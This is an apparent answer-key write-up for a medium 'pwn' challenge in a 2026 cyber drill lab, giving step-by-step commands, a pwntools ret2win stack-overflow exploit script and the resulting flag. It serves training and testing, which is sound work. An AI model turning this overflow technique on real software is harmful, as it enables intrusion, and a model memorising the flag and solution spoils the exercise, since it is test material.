# Solution — 07-pwn / medium

**Given to you:** `problem/07-pwn/medium/` → `problem.md`, `pwn2`

### Step 1 — Copy the provided binary into the lab working area

**Command**
```bash
cd /home/azureuser/hackathon-national-cyber-drill-2026
cp problem/07-pwn/medium/pwn2 lab/workspace/
```

### Step 2 — Start the lab and open a shell inside it

**Command**
```bash
./lab/lab.sh up
./lab/lab.sh shell
cd ~/workspace
chmod +x pwn2
```

### Step 3 — Check protections (checksec)

**Command**
```bash
checksec --file=pwn2
```

**Expected output**
```
No canary found   NX enabled   No PIE
```
No canary + No PIE → overwrite the return address with a fixed function address.

### Step 4 — Find the address of win() (nm)

**Command**
```bash
nm pwn2 | grep -iw win
```

**Expected output**
```
0000000000401156 T win
```

### Step 5 — Find the offset to the return address (cyclic + gdb)

**Command**
```bash
python3 -c "from pwn import cyclic; import sys; sys.stdout.buffer.write(cyclic(120))" > cyc.bin
gdb -q -batch -ex 'run < cyc.bin' -ex 'x/8bx $rsp' pwn2
```

**Expected output**
```
Program received signal SIGSEGV ...
0x7fff...:	0x73	0x61	0x61	0x61	0x74	0x61	0x61	0x61     ("saaataaa")
```
The bytes sitting at `$rsp` when it crashes are `saaataaa`. Find where that is in
the pattern:
```bash
python3 -c "from pwn import cyclic_find; print(cyclic_find(b'saaa'))"
```

**Expected output**
```
72
```

### Step 6 — Exploit with pwntools

Save as `solve.py`:
```python
from pwn import *
context.update(arch="amd64", log_level="error")
e = ELF("./pwn2")
payload = b"A"*72 + p64(e.symbols["win"])
p = process("./pwn2")
p.sendline(payload)
print(p.recvall(timeout=2).decode(errors="replace"))
```

**Command**
```bash
python3 solve.py | grep -oE 'NCD2026\{[^}]+\}'
```

**Expected output**
```
NCD2026{r3t2w1n_cl4ss1c_0v3rfl0w}
```

### Flag

```
NCD2026{r3t2w1n_cl4ss1c_0v3rfl0w}
```
